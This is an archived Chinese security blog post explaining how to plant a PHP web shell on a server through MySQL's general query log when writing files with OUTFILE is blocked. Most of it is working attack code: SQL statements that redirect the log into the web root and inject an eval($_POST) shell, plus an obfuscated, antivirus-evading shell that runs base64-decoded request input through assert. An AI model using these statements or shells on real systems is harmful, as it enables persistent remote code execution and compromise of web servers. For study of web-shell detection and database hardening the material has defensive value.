---
title: SQL语句利用日志写shell
author: Ridter
blog_name: Evi1cg's blog
blog_url: https://evi1cg.me/
source_url: https://evi1cg.me/archives/test1.html
published_at: '2017-03-22'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- Red Team
- Hack
- 半吊子程序猿
- web
summary: 'outfile被禁止，或者写入文件被拦截； 在数据库中操作如下：（必须是root权限） 1234567show variables like ''%general%''; #查看配置set global general_log
  = on; #开启general log模式set global general_log_fil...'
license: 版权归原作者所有
content_hash: sha256:ee46b2e666db2be1d26fd77e4c0a5daad0ec68f206c224c846cc70b1eab19a59
---

> **原文标题**：SQL语句利用日志写shell
> **作者 / 博客**：Ridter（[Evi1cg's blog](https://evi1cg.me/)）
> **原文链接**：<https://evi1cg.me/archives/test1.html>
> **发布日期**：2017-03-22 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

outfile被禁止，或者写入文件被拦截；

在数据库中操作如下：（必须是root权限）

```sql
show variables like '%general%';  #查看配置

set global general_log = on;  #开启general log模式

set global general_log_file = '/var/www/html/1.php';   #设置日志目录为shell地址

select '<?php eval($_POST[cmd]);?>'  #写入shell
```

SQL查询免杀shell的语句

```xml
SELECT "<?php $p = array('f'=>'a','pffff'=>'s','e'=>'fffff','lfaaaa'=>'r','nnnnn'=>'t');$a = array_keys($p);$_=$p['pffff'].$p['pffff'].$a[2];$_= 'a'.$_.'rt';$_(base64_decode($_REQUEST['username']));?>"
```

原文：[戳我](http://blog.cora-lab.org/287.html)
